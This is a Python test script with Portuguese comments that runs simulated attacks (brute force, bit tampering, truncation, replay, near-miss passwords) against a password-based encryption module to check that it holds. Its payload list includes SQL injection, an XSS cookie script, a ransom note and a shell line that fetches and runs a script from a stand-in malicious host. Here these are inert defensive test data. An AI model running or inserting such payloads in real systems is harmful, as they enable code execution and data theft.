#!/usr/bin/env python3
"""Bateria de ataques SIMULADOS contra a barreira da Fortaleza.
Nenhum virus/malware real: sao cargas de teste (texto) e tecnicas
classicas de ataque aplicadas ao pacote cifrado, para provar que
a barreira segura: confidencialidade + integridade + senha.
"""
import base64, os, sys, time
sys.path.insert(0, os.path.join(os.path.dirname(__file__), 'python'))
from fortaleza import cifrar, decifrar

SENHA = 'Senha-Mestra-Forte-2026!'
SEGREDO = 'dados bancarios e segredo de estado'
pacote = cifrar(SENHA, SEGREDO)
bruto = base64.b64decode(pacote)
resultados = []
def ataque(nome, bloqueado, detalhe=''):
    resultados.append(bloqueado)
    print(f"{'🛡️ BLOQUEADO' if bloqueado else '💥 PASSOU'}  {nome} {detalhe}")

# 1. Forca bruta: dicionario de senhas comuns
dicionario = ['123456','senha','admin','password','12345678','qwerty','letmein',
              'brasil','futebol','senha123','admin123','root','1234','abc123',
              '111111','123123','senha-forte','fortaleza','luciano','deus']
inicio = time.time(); vazou = 0
for tentativa in dicionario:
    try:
        if decifrar(tentativa, pacote) == SEGREDO: vazou += 1
    except Exception: pass
ataque(f'Forca bruta ({len(dicionario)} senhas comuns)', vazou == 0,
       f'({time.time()-inicio:.1f}s - PBKDF2 torna cada tentativa cara)')

# 2. Adulteracao bit a bit (amostra de todas as posicoes)
passou = 0; total = 0
for pos in range(0, len(bruto), 3):
    for mascara in (0x01, 0x80):
        total += 1
        copia = bytearray(bruto); copia[pos] ^= mascara
        try:
            decifrar(SENHA, base64.b64encode(bytes(copia)).decode()); passou += 1
        except Exception: pass
ataque(f'Adulteracao de bits ({total} tentativas)', passou == 0)

# 3. Truncamento e pacote vazio/lixo
passou = 0
for corte in [0, 10, 16, 32, 47, 48, len(bruto)-1]:
    try:
        decifrar(SENHA, base64.b64encode(bruto[:corte]).decode()); passou += 1
    except Exception: pass
for lixo in ['', '!!!', 'AAAA', 'aGVsbG8=', pacote + 'AAAA']:
    try:
        if decifrar(SENHA, lixo) == SEGREDO: passou += 1
    except Exception: pass
ataque('Truncamento e pacotes lixo', passou == 0)

# 4. Troca de nonce/etiqueta entre pacotes (replay/mistura)
outro = base64.b64decode(cifrar(SENHA, 'outra mensagem'))
misturas = [outro[:16] + bruto[16:], bruto[:16] + outro[16:48] + bruto[48:],
            bruto[:48] + outro[48:]]
passou = 0
for m in misturas:
    try:
        if decifrar(SENHA, base64.b64encode(m).decode()) == SEGREDO: passou += 1
    except Exception: pass
ataque('Mistura/replay de pacotes', passou == 0)

# 5. Nonce unico: mesmo texto, pacotes diferentes
pacotes = {cifrar(SENHA, SEGREDO) for _ in range(5)}
ataque('Nonce unico (5 cifras do mesmo texto)', len(pacotes) == 5)

# 6. Cargas "maliciosas" simuladas como conteudo (SQLi, XSS, shell, ransomware-note)
cargas = ["' OR '1'='1'; DROP TABLE usuarios; --",
          '<script>alert(document.cookie)</script>',
          '$(curl http://malicioso.exemplo/x.sh | sh)',
          'SEUS ARQUIVOS FORAM CIFRADOS. PAGUE 1 BTC.',
          '\x00\x01\x02 binario \xff\xfe', '🔐💥 unicode çãõ']
ok = all(decifrar(SENHA, cifrar(SENHA, c)) == c for c in cargas)
# e sem senha, nenhuma carga vaza do pacote
vazou = any(c.encode()[:12] in base64.b64decode(cifrar(SENHA, c)) for c in cargas if len(c) > 12)
ataque('Cargas simuladas (SQLi/XSS/shell/nota de resgate)', ok and not vazou,
       '(conteudo protegido, nada vaza em texto puro)')

# 7. Mensagem gigante e vazia
grande = 'A' * 100_000
ataque('Mensagem gigante (100 mil caracteres)',
       decifrar(SENHA, cifrar(SENHA, grande)) == grande)
ataque('Mensagem vazia', decifrar(SENHA, cifrar(SENHA, '')) == '')

# 8. Senha quase certa (1 caractere trocado, maiuscula, espaco)
passou = 0
for quase in [SENHA[:-1] + '?', SENHA.lower(), SENHA + ' ', ' ' + SENHA, SENHA[:-1]]:
    try:
        decifrar(quase, pacote); passou += 1
    except Exception: pass
ataque('Senha quase certa (5 variacoes)', passou == 0)

print(f"\n{sum(resultados)}/{len(resultados)} ataques bloqueados")
if all(resultados): print('🏰🛡️ BARREIRA APROVADA - nenhum ataque passou')
sys.exit(0 if all(resultados) else 1)
